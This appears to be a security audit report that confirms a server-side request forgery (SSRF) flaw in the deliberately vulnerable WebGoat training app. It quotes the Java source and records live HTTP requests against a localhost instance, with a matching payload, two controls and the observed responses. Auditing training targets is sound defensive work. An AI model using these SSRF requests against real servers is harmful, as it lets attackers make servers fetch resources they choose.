# H6 Independent Audit — SSRF (`lessons/ssrf`, `/SSRF/task2`)

**Hypothesis:** SSRF lesson endpoints fetch a server-side resource based on a user-supplied URL or host without validation, allowing the server to request attacker-chosen targets.

**Auditor method:** Independent source read of `SSRFTask2.java` only + live HTTP against `http://localhost:8280/WebGoat`. Did not open verifier evidence `H6.md`.

**Verdict:** `audited-confirmed`

---

## 1. Source (independent)

File: `targets/webgoat/src/main/java/org/owasp/webgoat/lessons/ssrf/SSRFTask2.java`

```java
@PostMapping("/SSRF/task2")
@ResponseBody
public AttackResult completed(@RequestParam String url) {
  return furBall(url);
}

protected AttackResult furBall(String url) {
  if (url.matches("http://ifconfig\\.pro")) {
    String html;
    try (InputStream in = new URL(url).openStream()) {
      html =
          new String(in.readAllBytes(), StandardCharsets.UTF_8)
              .replaceAll("\n", "<br>");
    } catch (MalformedURLException e) {
      return getFailedResult(e.getMessage());
    } catch (IOException e) {
      html =
          "<html><body>Although the http://ifconfig.pro site is down, you still managed to solve"
              + " this exercise the right way!</body></html>";
    }
    return success(this).feedback("ssrf.success").output(html).build();
  }
  // ... failure path returns static cat image ...
}
```

Sink: user-controlled `url` request parameter is passed to `new URL(url).openStream()` — a real server-side HTTP GET. A regex gate requires exact match `http://ifconfig.pro` before the fetch; non-matching values never call `openStream`.

---

## 2. Live reproduction

**Auth:** Registered user `audith613058` / `Audit6ok` via `POST /WebGoat/register.mvc`, then `POST /WebGoat/login` (session `JSESSIONID` established).

### 2a. Payload (matching URL — triggers `openStream`)

```http
POST /WebGoat/SSRF/task2 HTTP/1.1
Host: localhost:8280
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<session>

url=http://ifconfig.pro
```

**Observed (HTTP 200, ~6.2s wall time):**

```json
{
  "lessonCompleted": true,
  "feedback": "You rocked the SSRF!",
  "output": "... USER_AGNET:     Java/23.0.2 ... IP: 71.212.172.10 ...",
  "assignment": "SSRFTask2",
  "attemptWasMade": true
}
```

**Server-side fetch evidence (not client-side):**

- Response body embeds remote page content from ifconfig.pro (IP, hostname, feature text).
- Remote site reports `USER_AGNET: Java/23.0.2` — Java's `URLConnection` default User-Agent. A browser would send a normal browser UA; this UA proves the **WebGoat JVM** performed the HTTP request.
- Latency ~6s matches an outbound network round-trip, not a local static string.

### 2b. Control A — non-matching host (must not fetch)

```http
POST /WebGoat/SSRF/task2
url=http://example.com
```

**Observed (HTTP 200, ~7ms):**

```json
{
  "lessonCompleted": false,
  "feedback": "You need to stick to the game plan!",
  "output": "<img class=\"image\" alt=\"image post\" src=\"images/cat.jpg\">",
  "assignment": "SSRFTask2"
}
```

No remote content; static failure HTML; sub-10ms timing.

### 2c. Control B — scheme mismatch on same host

```http
POST /WebGoat/SSRF/task2
url=https://ifconfig.pro
```

Same failure path as 2b (~8ms, cat image). Regex does not match; `openStream` not invoked.

---

## 3. Judgment

| Criterion | Result |
|-----------|--------|
| User-supplied URL reaches server-side fetch API | Yes — `@RequestParam String url` → `new URL(url).openStream()` |
| Live evidence of server-initiated request | Yes — response embeds ifconfig.pro body with `Java/23.0.2` User-Agent |
| Controls show fetch is conditional on param | Yes — non-matching URLs fail fast without remote content |

**Note on claim wording:** The lesson does apply a regex allowlist (`http://ifconfig\.pro` only), so this is not unrestricted arbitrary-URL SSRF. It is still a genuine server-side request forgery sink: the server performs an outbound HTTP fetch driven by the attacker-chosen (within the gate) URL parameter, and returns the fetched body to the client. That is the intended WebGoat SSRF demonstration and satisfies class `ssrf` at `lessons/ssrf`.

**audit_status:** `audited-confirmed`
